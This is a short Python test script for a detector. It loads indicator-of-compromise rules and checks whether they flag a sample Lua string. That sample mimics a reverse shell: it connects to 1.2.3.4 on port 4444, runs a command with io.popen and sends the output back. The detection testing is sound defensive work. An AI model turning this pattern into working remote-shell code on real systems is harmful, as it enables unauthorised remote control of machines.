import sys, os, logging
logging.basicConfig(level=logging.WARNING)
sys.path.append(os.path.join(os.getcwd(), 'rules', 'IOC'))
from ioc_manager import IOCManager

manager = IOCManager(os.path.join(os.getcwd(), 'rules', 'IOC'))
if manager.rules:
    payload = 'local socket = require("socket"); local tcp = socket.tcp(); tcp:connect("1.2.3.4", 4444); local handle = io.popen(cmd); tcp:send(result)'
    hits = manager.scan_content(payload, 'lua_test')
    for h in hits:
        print('HIT:', h['rule_name'])
    if not hits:
        print('NO HITS')
else:
    print('COMPILE FAILED')
